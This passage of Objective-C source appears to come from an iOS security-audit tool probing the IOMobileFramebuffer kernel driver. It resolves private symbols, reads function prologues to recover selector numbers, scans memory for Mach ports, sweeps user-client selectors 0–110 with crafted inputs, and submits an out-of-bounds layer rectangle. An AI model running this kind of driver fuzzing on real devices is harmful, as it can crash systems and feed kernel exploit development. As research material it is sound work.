                    void *fSwapWait = dlsym(iomfbFw, "IOMobileFramebufferSwapWait");
                    kp_iomfb_swap_cancel_fn fSwapCancel = (kp_iomfb_swap_cancel_fn)dlsym(iomfbFw, "IOMobileFramebufferSwapCancel");
                    void *fSwapDirty = dlsym(iomfbFw, "IOMobileFramebufferSwapDirtyRegion");
                    void *fSwapStart = dlsym(iomfbFw, "IOMobileFramebufferSwapStart");
                    kp_iomfb_swap_end1_fn fSwapEnd1 = (kp_iomfb_swap_end1_fn)fSwapEnd;
                    kp_iomfb_get_size_fn fGetDispSize = (kp_iomfb_get_size_fn)dlsym(iomfbFw, "IOMobileFramebufferGetDisplaySize");
                    kp_iomfb_swap_set_layer_fn fSwapSetLayerFn = (kp_iomfb_swap_set_layer_fn)fSwapSetLayer;
                    uint32_t sbId = 0, sbId2 = 0;
                    kern_return_t sbKr = (mainKr == KERN_SUCCESS && mainDisp && fSwapBegin) ? fSwapBegin(mainDisp, &sbId) : (kern_return_t)0xe00002bd;
                    kern_return_t sbEndKr = (sbKr == KERN_SUCCESS && mainDisp && fSwapEnd) ? fSwapEnd(mainDisp, sbId) : (kern_return_t)0xe00002bd;
                    kern_return_t sbKr2 = (mainKr == KERN_SUCCESS && mainDisp && fSwapBegin) ? fSwapBegin(mainDisp, &sbId2) : (kern_return_t)0xe00002bd;
                    kern_return_t sbCanKr = (sbKr2 == KERN_SUCCESS && mainDisp && fSwapCancel) ? fSwapCancel(mainDisp, sbId2) : (kern_return_t)0xe00002bd;
                    [report appendFormat:@"  IOMFB swap27_3: syms=(begin=%d,wait=%d,cancel=%d,dirty=%d,start=%d) swapBegin=0x%x(id=%u) end=0x%x cancel=(0x%x,id=%u->0x%x)\n",
                     fSwapBegin != NULL, fSwapWait != NULL, fSwapCancel != NULL, fSwapDirty != NULL, fSwapStart != NULL,
                     (unsigned)sbKr, sbId, (unsigned)sbEndKr, (unsigned)sbKr2, sbId2, (unsigned)sbCanKr];

                    // Scan extra IOMobileFramebufferSwap* symbols + externalMethod swap selectors on fbC (27.3b3 24C5058a blit/swap_submit_with_tags)
                    const char *extraSwapSyms[] = {
                        "IOMobileFramebufferSwapSetBlit",
                        "IOMobileFramebufferSwapSetLayerList",
                        "IOMobileFramebufferSwapSetDisplaySize",
                        "IOMobileFramebufferSwapSetColorMatrix",
                        "IOMobileFramebufferSwapSetGammaTable",
                        "IOMobileFramebufferSwapSetTimestamp",
                        "IOMobileFramebufferSwapSetDebugFlags",
                        "IOMobileFramebufferSwapSetEventFlags",
                        "IOMobileFramebufferSwapSetBackgroundColor",
                        "IOMobileFramebufferSwapSetBrightness",
                        "IOMobileFramebufferSwapSignal",
                        "IOMobileFramebufferSwapWorkAvailable",
                        "IOMobileFramebufferGetLayerDefaultSurface",
                        "IOMobileFramebufferGetServiceObject",
                        "IOMobileFramebufferGetID"
                    };
                    NSMutableArray<NSString *> *foundSwapSyms = [NSMutableArray array];
                    for (size_t si = 0; si < sizeof(extraSwapSyms) / sizeof(extraSwapSyms[0]); si++) {
                        if (dlsym(iomfbFw, extraSwapSyms[si]) != NULL) {
                            [foundSwapSyms addObject:[NSString stringWithUTF8String:extraSwapSyms[si] + 21]];
                        }
                    }
                    // Safe fbC swap-selector sweep using a live swapBegin id + IOMFB metadata, mainDisp port inspection & PAC-stripped prologue read
                    typedef kern_return_t (*kp_iomfb_get_id_fn)(void *, uint32_t *);
                    typedef kp_io_service_t (*kp_iomfb_get_svc_fn)(void *);
                    typedef kern_return_t (*kp_iomfb_get_layer_surf_fn)(void *, int, IOSurfaceRef *);
                    kp_iomfb_get_id_fn fGetID = (kp_iomfb_get_id_fn)dlsym(iomfbFw, "IOMobileFramebufferGetID");
                    kp_iomfb_get_svc_fn fGetSvc = (kp_iomfb_get_svc_fn)dlsym(iomfbFw, "IOMobileFramebufferGetServiceObject");
                    kp_iomfb_get_layer_surf_fn fGetDefSurf = (kp_iomfb_get_layer_surf_fn)dlsym(iomfbFw, "IOMobileFramebufferGetLayerDefaultSurface");
                    uint32_t fbIdVal = 0;
                    kp_io_service_t fbSvcObj = 0;
                    IOSurfaceRef defSurf = NULL;
                    CGSize dispSz = CGSizeZero;
                    kern_return_t fbIdKr = (mainKr == KERN_SUCCESS && mainDisp && fGetID) ? fGetID(mainDisp, &fbIdVal) : (kern_return_t)0xe00002bd;
                    if (mainKr == KERN_SUCCESS && mainDisp && fGetSvc) fbSvcObj = fGetSvc(mainDisp);
                    kern_return_t fbDefKr = (mainKr == KERN_SUCCESS && mainDisp && fGetDefSurf) ? fGetDefSurf(mainDisp, 0, &defSurf) : (kern_return_t)0xe00002bd;
                    kern_return_t dispSzKr = (mainKr == KERN_SUCCESS && mainDisp && fGetDispSize) ? fGetDispSize(mainDisp, &dispSz) : (kern_return_t)0xe00002bd;
                    if (defSurf) CFRelease(defSurf);

                    // Inspect mainDisp struct for internal Mach send rights (io_connect_t / io_service_t)
                    NSMutableArray<NSString *> *dispPorts = [NSMutableArray array];
                    if (mainKr == KERN_SUCCESS && mainDisp) {
                        uint32_t dispWords[64] = {0};
                        vm_size_t dispGot = 0;
                        if (vm_read_overwrite(mach_task_self(), (vm_address_t)mainDisp, sizeof(dispWords), (vm_address_t)dispWords, &dispGot) == KERN_SUCCESS) {
                            for (size_t wi = 0; wi < dispGot / 4 && dispPorts.count < 8; wi++) {
                                mach_port_t cand = (mach_port_t)dispWords[wi];
                                if (cand == MACH_PORT_NULL || (cand & 0x3) != 0x3) continue;
                                mach_port_type_t ptype = 0;
                                if (mach_port_type(mach_task_self(), cand, &ptype) == KERN_SUCCESS && (ptype & MACH_PORT_TYPE_SEND)) {
                                    NSString *pCls = KPCopyIOObjectClassName(io, cand);
                                    [dispPorts addObject:[NSString stringWithFormat:@"@0x%zx=0x%x(%@)", wi * 4, (unsigned)cand, pCls ?: @"?"]];
                                }
                            }
                        }
                    }

                    // Test IOMobileFramebufferSwapSetLayer + SwapCancel / SwapEnd with a small valid BGRA IOSurface (27_3_24C5058a swap_submit_with_tags)
                    kern_return_t slBeginKr = (kern_return_t)0xe00002bd, slSetKr = (kern_return_t)0xe00002bd, slCanKr = (kern_return_t)0xe00002bd;
                    kern_return_t slBegin2Kr = (kern_return_t)0xe00002bd, slSet2Kr = (kern_return_t)0xe00002bd, slEnd2Kr = (kern_return_t)0xe00002bd;
                    kern_return_t slBadSetKr = (kern_return_t)0xe00002bd, slBadEndKr = (kern_return_t)0xe00002bd;
                    if (mainKr == KERN_SUCCESS && mainDisp && fSwapBegin && fSwapSetLayerFn) {
                        IOSurfaceRef testLayerSurf = IOSurfaceCreate((__bridge CFDictionaryRef)@{
                            (__bridge NSString *)kIOSurfaceWidth: @64,
                            (__bridge NSString *)kIOSurfaceHeight: @64,
                            (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                            (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                        });
                        if (testLayerSurf) {
                            CGRect rc = CGRectMake(0, 0, 64, 64);
                            uint32_t slId1 = 0;
                            [KPLog.shared setBreadcrumb:@"v5.iosurface.iofb:swap_setlayer_cancel"];
                            slBeginKr = fSwapBegin(mainDisp, &slId1);
                            if (slBeginKr == KERN_SUCCESS) {
                                slSetKr = fSwapSetLayerFn(mainDisp, 0, testLayerSurf, rc, rc, 0);
                                if (fSwapCancel) slCanKr = fSwapCancel(mainDisp, slId1);
                                else if (fSwapEnd1) slCanKr = fSwapEnd1(mainDisp);
                            }
                            uint32_t slId2 = 0;
                            [KPLog.shared setBreadcrumb:@"v5.iosurface.iofb:swap_setlayer_end"];
                            slBegin2Kr = fSwapBegin(mainDisp, &slId2);
                            if (slBegin2Kr == KERN_SUCCESS) {
                                slSet2Kr = fSwapSetLayerFn(mainDisp, 0, testLayerSurf, rc, rc, 0);
                                if (fSwapEnd1) slEnd2Kr = fSwapEnd1(mainDisp);
                            }
                            uint32_t slId3 = 0;
                            [KPLog.shared setBreadcrumb:@"v5.iosurface.iofb:swap_setlayer_oob"];
                            if (fSwapBegin(mainDisp, &slId3) == KERN_SUCCESS) {
                                CGRect oobRc = CGRectMake(-16, -16, 4096, 4096);
                                slBadSetKr = fSwapSetLayerFn(mainDisp, 0, testLayerSurf, oobRc, rc, 0);
                                if (fSwapEnd1) slBadEndKr = fSwapEnd1(mainDisp);
                            }
                            CFRelease(testLayerSurf);
                        }
                    }

                    const char *inspectSyms[] = {
                        "IOMobileFramebufferSwapBegin", "IOMobileFramebufferSwapEnd", "IOMobileFramebufferSwapCancel",
                        "IOMobileFramebufferSwapSetLayer", "IOMobileFramebufferSwapSetBlit", "IOMobileFramebufferSwapDirtyRegion",
                        "IOMobileFramebufferSwapWait", "IOMobileFramebufferSwapSetColorMatrix", "IOMobileFramebufferSwapSignal"
                    };
                    NSMutableArray<NSString *> *decodedSels = [NSMutableArray array];
                    for (size_t ii = 0; ii < sizeof(inspectSyms) / sizeof(inspectSyms[0]); ii++) {
                        void *symPtr = dlsym(iomfbFw, inspectSyms[ii]);
                        if (!symPtr) continue;
                        uintptr_t rawPtr = (uintptr_t)symPtr;
#if __has_feature(ptrauth_calls)
                        rawPtr = (uintptr_t)ptrauth_strip(symPtr, ptrauth_key_function_pointer);
#else
                        rawPtr &= 0x00007FFFFFFFFFFFULL;
#endif
                        uint32_t insns[24] = {0};
                        vm_size_t gotBytes = 0;
                        kern_return_t rKr = vm_read_overwrite(mach_task_self(), (vm_address_t)rawPtr, sizeof(insns), (vm_address_t)insns, &gotBytes);
                        if (rKr == KERN_SUCCESS && gotBytes >= 16) {
                            NSMutableArray<NSString *> *imms = [NSMutableArray array];
                            for (size_t k = 0; k < gotBytes / 4; k++) {
                                uint32_t ins = insns[k];
                                if ((ins & 0xFFE0001F) == 0x52800001) { // MOVZ W1, #imm
                                    [imms addObject:[NSString stringWithFormat:@"w1=%u", (ins >> 5) & 0xFFFF]];
                                } else if ((ins & 0xFFE0001F) == 0x52800002) { // MOVZ W2, #imm
                                    [imms addObject:[NSString stringWithFormat:@"w2=%u", (ins >> 5) & 0xFFFF]];
                                }
                            }
                            [decodedSels addObject:[NSString stringWithFormat:@"%s(%@)",
                                                    inspectSyms[ii] + 21, imms.count ? [imms componentsJoinedByString:@","] : @"branch"]];
                        } else {
                            vm_address_t ra = (vm_address_t)rawPtr; vm_size_t rsz = 0;
                            vm_region_basic_info_data_64_t rbi = {0};
                            mach_msg_type_number_t rcnt = VM_REGION_BASIC_INFO_COUNT_64;
                            mach_port_t robj = MACH_PORT_NULL;
                            kern_return_t rgKr = vm_region_64(mach_task_self(), &ra, &rsz, VM_REGION_BASIC_INFO_64, (vm_region_info_t)&rbi, &rcnt, &robj);
                            if (robj != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), robj);
                            [decodedSels addObject:[NSString stringWithFormat:@"%s(rd=0x%x,p=0x%x)",
                                                    inspectSyms[ii] + 21, (unsigned)rKr, rgKr == KERN_SUCCESS ? (unsigned)rbi.protection : 0xffU]];
                        }
                    }

                    uint32_t swId3 = 0;
                    kern_return_t sbKr3 = (mainKr == KERN_SUCCESS && mainDisp && fSwapBegin) ? fSwapBegin(mainDisp, &swId3) : (kern_return_t)0xe00002bd;
                    NSMutableArray<NSString *> *swapSelHits = [NSMutableArray array];
                    if (sbKr3 == KERN_SUCCESS) {
                        uint8_t *stZero = (uint8_t *)calloc(1, 4096);
                        const size_t stLens[] = { 16, 32, 64, 128, 256, 512, 768, 1024, 2048, 4096 };
                        if (stZero) {
                            for (uint32_t sel = 0; sel <= 110 && swapSelHits.count < 48; sel++) {
                                if (sel == 4 || sel == 7 || sel == 8 || sel == 18 || sel == 25 || sel == 72 || sel == 77 || sel == 80 || sel == 82 || sel == 91 || sel == 92 || sel == 98) continue;
                                BOOL hit = NO;
                                for (uint32_t scN = 1; scN <= 6; scN++) {
                                    uint64_t scIn[6] = { (uint64_t)swId3, 0, 0, 0, 0, 0 };
                                    uint64_t scOut[4] = {0};
                                    uint32_t oc = 4;
                                    kern_return_t krN = io->callMethod(fbC, sel, scIn, scN, NULL, 0, scOut, &oc, NULL, NULL);
                                    if (krN != (kern_return_t)0xe00002c2 && krN != (kern_return_t)0xe00002c7) {
                                        [swapSelHits addObject:[NSString stringWithFormat:@"%u(%usc)=0x%x(oc=%u)", sel, scN, (unsigned)krN, oc]];
                                        hit = YES;
                                        break;
                                    }
                                }
                                if (hit) continue;
                                for (size_t li = 0; li < sizeof(stLens) / sizeof(stLens[0]); li++) {
                                    memset(stZero, 0, stLens[li]);
                                    uint32_t *sp32 = (uint32_t *)stZero;
                                    sp32[0] = swId3;
                                    sp32[1] = 0;
                                    uint8_t stOut[128] = {0};
                                    size_t stOutSz = sizeof(stOut);
                                    kern_return_t krs = io->callMethod(fbC, sel, NULL, 0, stZero, stLens[li], NULL, NULL, stOut, &stOutSz);
                                    if (krs != (kern_return_t)0xe00002c2 && krs != (kern_return_t)0xe00002c7) {
                                        [swapSelHits addObject:[NSString stringWithFormat:@"%u(st%zu)=0x%x(o=%zu)", sel, stLens[li], (unsigned)krs, stOutSz]];
                                        break;
                                    }
                                }
                            }
                            free(stZero);
                        }
                        if (fSwapCancel) fSwapCancel(mainDisp, swId3);
                        else if (fSwapEnd) fSwapEnd(mainDisp, swId3);
                    }
                    [report appendFormat:@"  IOMFB swap_v5: id=(0x%x:%u) svc=0x%x defSurf=0x%x(%p) sz=(0x%x:%.0fx%.0f) ports=[%@] sl=(c:0x%x/0x%x/0x%x,e:0x%x/0x%x/0x%x,oob:0x%x/0x%x) insns=[%@] fbSels=[%@]\n",
                     (unsigned)fbIdKr, fbIdVal, (unsigned)fbSvcObj, (unsigned)fbDefKr, defSurf,
                     (unsigned)dispSzKr, dispSz.width, dispSz.height,
                     dispPorts.count ? [dispPorts componentsJoinedByString:@","] : @"none",
                     (unsigned)slBeginKr, (unsigned)slSetKr, (unsigned)slCanKr,
                     (unsigned)slBegin2Kr, (unsigned)slSet2Kr, (unsigned)slEnd2Kr,
                     (unsigned)slBadSetKr, (unsigned)slBadEndKr,
                     decodedSels.count ? [decodedSels componentsJoinedByString:@","] : @"none",
                     swapSelHits.count ? [swapSelHits componentsJoinedByString:@","] : @"none"];
                    [report appendFormat:@"  IOMFB swap_extra: syms=[%@]\n",
                     foundSwapSyms.count ? [foundSwapSyms componentsJoinedByString:@","] : @"none"];
                }

                io->serviceClose(fbC);
            }
        }
        io->objectRelease(iofbSvc);
    }

    [report appendString:@"\nVERDICT: IOSURFACE_IOFB_AUDITED\n"];
    return report;
}

@end
